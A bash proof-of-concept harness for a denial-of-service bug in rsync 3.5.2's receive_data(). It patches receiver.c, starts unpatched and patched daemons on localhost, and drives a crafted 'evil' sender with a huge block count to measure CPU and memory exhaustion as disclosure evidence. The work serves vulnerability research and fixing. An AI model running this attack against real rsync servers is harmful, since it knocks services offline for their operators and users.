#!/bin/bash
# ---------------------------------------------------------------------------
# R-01 FINAL verification: rsync 3.5.2 receive_data() unbounded flength loop
#
# Four strictly controlled experiments against the SAME unmodified receiver
# binary, plus one patched receiver, to produce CVE-grade evidence:
#
#   A  normal sum header, unpatched daemon        -> baseline (fast)
#   B  crafted sum header, default --max-alloc   -> backstop aborts early
#   C  crafted sum header + --max-alloc=0        -> sustained CPU/RSS exhaustion
#   D  crafted sum header + --max-alloc=0, PATCHED daemon -> fast, no loop
#
# D is the decisive control: applying the same clamp that match.c already has
# on the sender side makes the attack disappear.
#
# Only the *sender* binary is instrumented (to emit a crafted sum header).
# The receiver under test is the stock rsync 3.5.2 build (ASan/UBSan enabled).
# ---------------------------------------------------------------------------
set -u
R=/root/vulnresearch
W=$R/work
P=$R/poc/rsync_r01
EV=$P/evidence_final.txt
GOOD=$W/rsync-asan/rsync
EVIL=$W/rsync-evil/rsync
FIXED=$W/rsync-fixed/rsync
P_UNPATCHED=8873
P_PATCHED=8874
: > "$EV"

log(){ echo "$*" | tee -a "$EV"; }
cleanup_all(){ pkill -9 -x rsync 2>/dev/null; sleep 1; }
elapsed(){ awk -v a="$1" -v b="$2" 'BEGIN{printf "%.2f", b-a}'; }

export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:halt_on_error=0:symbolize=0
export UBSAN_OPTIONS=halt_on_error=0:print_stacktrace=1

log "=============================================================="
log "R-01 FINAL VERIFICATION  $(date -Iseconds)"
log "rsync: $($GOOD --version 2>/dev/null | head -n 1)"
log "kernel: $(uname -r)   cpus: $(nproc)"
log "=============================================================="

cleanup_all

# --------------------------------------------------------------------------
log ""
log "=== [1] build PATCHED receiver (receiver.c only) ==="
rm -rf "$W/rsync-fixed"
cp -a "$W/rsync-asan" "$W/rsync-fixed"
python3 - <<'PY'
p = "/root/vulnresearch/work/rsync-fixed/receiver.c"
s = open(p).read()
old = ("\t\tsum.flength = (OFF_T)sum.count * sum.blength;\n"
       "\t\tif (sum.remainder)\n"
       "\t\t\tsum.flength -= sum.blength - sum.remainder;\n")
new = old + ("\t\t/* Mirror the sender-side clamp in match.c: a hostile peer must\n"
             "\t\t * not be able to claim a verified prefix longer than the basis\n"
             "\t\t * file we actually have on disk. */\n"
             "\t\tif (sum.flength > size_r)\n"
             "\t\t\tsum.flength = size_r;\n")
if old not in s:
    raise SystemExit("PATCH_ANCHOR_NOT_FOUND")
open(p, "w").write(s.replace(old, new, 1))
open("/root/vulnresearch/work/rsync-fixed/.wb_patched", "w").write("ok")
print("PATCHED receiver.c")
PY
if [ ! -f "$W/rsync-fixed/.wb_patched" ]; then log "PATCH_FAIL"; exit 1; fi
( cd "$W/rsync-fixed" && make -j6 > "$P/fixed_make.log" 2>&1 ) || {
    log "FIXED_BUILD_FAIL"; tail -25 "$P/fixed_make.log" | tee -a "$EV"; exit 1; }
log "FIXED_BUILD_OK"
log "--- proposed patch ---"
diff -u "$W/rsync-asan/receiver.c" "$W/rsync-fixed/receiver.c" | tee -a "$EV"

# --------------------------------------------------------------------------
log ""
log "=== [2] fixtures ==="
mkdir -p "$P/src" "$P/dest_u" "$P/dest_p" "$P/logs"
dd if=/dev/urandom of="$P/src/basis.bin" bs=1K count=1024 status=none
reset_basis(){
    head -c 524288 "$P/src/basis.bin" > "$P/dest_u/basis.bin"
    head -c 524288 "$P/src/basis.bin" > "$P/dest_p/basis.bin"
}
reset_basis
mkconf(){
cat > "$P/rsyncd_$1.conf" <<EOF
pid file = $P/rsyncd_$1.pid
port = $2
address = 127.0.0.1
use chroot = no
max connections = 4
log file = $P/logs/rsyncd_$1.log
transfer logging = no
[test]
  path = $3
  read only = no
  uid = root
  gid = root
EOF
}
mkconf unpatched "$P_UNPATCHED" "$P/dest_u"
mkconf patched   "$P_PATCHED"   "$P/dest_p"
log "fixtures: source=1048576B basis=524288B"

start_daemon(){ # $1=label $2=binary $3=config $4=logfile
    "$2" --daemon --config="$3" --no-detach > "$4" 2>&1 &
    local pid=$!
    sleep 2
    if ! kill -0 "$pid" 2>/dev/null; then
        log "DAEMON_FAIL[$1]"; cat "$4" | tee -a "$EV"; exit 1
    fi
    log "DAEMON[$1]_PID=$pid BINARY=$2 PORT_FROM_CONF=$3"
}

# CPU/RSS sampler: exact comm match, no 'args' truncation problems.
sample(){ # $1=duration $2=outfile
    : > "$2"
    ( for i in $(seq 1 "$1"); do
          ps -eo pid,comm,pcpu,rss,etime --sort=-pcpu \
            | awk -v t="$i" '$2=="rsync" {printf "t=%02ds pid=%s cpu=%s%% rss=%sKB elapsed=%s\n", t,$1,$3,$4,$5}' \
            >> "$2"
          sleep 1
      done ) &
    SAMPLER=$!
}

run_case(){ # $1=label $2=port $3=extra_client_args $4=evil_count(0=none) $5=timeout
    local label=$1 port=$2 extra=$3 cnt=$4 to=$5
    local cli="$GOOD"
    [ "$cnt" != "0" ] && cli="$EVIL"
    reset_basis
    local sfile="$P/logs/${label}_cpu.txt"
    local logfile="$P/logs/${label}.log"
    sample "$to" "$sfile"
    local t0=$(date +%s.%N)
    if [ "$cnt" = "0" ]; then
        timeout -k 2 "$to" "$cli" -a --no-W --append-verify --port="$port" \
            $extra "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$logfile" 2>&1
    else
        timeout -k 2 "$to" env WB_EVIL_COUNT="$cnt" "$cli" \
            -a --no-W --append-verify --port="$port" \
            $extra "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$logfile" 2>&1
    fi
    local rc=$?
    local t1=$(date +%s.%N)
    kill "$SAMPLER" 2>/dev/null
    wait "$SAMPLER" 2>/dev/null
    log ""
    log "--- CASE $label ---"
    log "client=$cli port=$port extra='$extra' evil_count=$cnt timeout=${to}s"
    log "RC=$rc ELAPSED=$(elapsed "$t0" "$t1")s"
    log "peak_cpu=$(awk -F'cpu=' '{split($2,a,"%"); if(a[1]+0>m)m=a[1]+0} END{printf "%.1f",m+0}' "$sfile")%"
    log "peak_rss=$(awk -F'rss=' '{split($2,a,"KB"); if(a[1]+0>m)m=a[1]+0} END{printf "%d",m+0}' "$sfile")KB"
    log "samples=$(wc -l < "$sfile")"
    log "cpu_timeline:"; sed 's/^/    /' "$sfile" | tail -n 8 | tee -a "$EV"
    log "client_log_tail:"; tail -n 6 "$logfile" | sed 's/^/    /' | tee -a "$EV"
    log "injection_marker: $(grep -h 'WB_INJECT' "$logfile" 2>/dev/null | head -1)"
    log "sanitizer: $(grep -hE 'ERROR: AddressSanitizer|runtime error:' "$logfile" "$P/logs/rsyncd_unpatched.log" "$P/logs/rsyncd_patched.log" 2>/dev/null | head -2)"
    cleanup_all
    # restart both daemons for the next case
    start_daemon unpatched "$GOOD"  "$P/rsyncd_unpatched.conf" "$P/logs/daemon_u.log"
    start_daemon patched   "$FIXED" "$P/rsyncd_patched.conf"   "$P/logs/daemon_p.log"
}

log ""
log "=== [3] start both daemons ==="
start_daemon unpatched "$GOOD"  "$P/rsyncd_unpatched.conf" "$P/logs/daemon_u.log"
start_daemon patched   "$FIXED" "$P/rsyncd_patched.conf"   "$P/logs/daemon_p.log"

log ""
log "=== [4] controlled experiments ==="
run_case A_control_normal        "$P_UNPATCHED" ""                   0          25
run_case B_evil_default_alloc    "$P_UNPATCHED" ""                   2147483647 20
run_case C_evil_maxalloc0        "$P_UNPATCHED" "--max-alloc=0"      2147483647 14
run_case D_evil_patched_daemon   "$P_PATCHED"   "--max-alloc=0"      2147483647 20

log ""
log "=== [5] final state ==="
cleanup_all
log "remaining_rsync=$(ps -eo comm | grep -c '^rsync$')"
log "core_pattern=$(cat /proc/sys/kernel/core_pattern)"
log "fuzz_service=$(systemctl is-active wb-vuln-fuzz 2>/dev/null)"
log "EVIDENCE=$EV"
log "DONE $(date -Iseconds)"
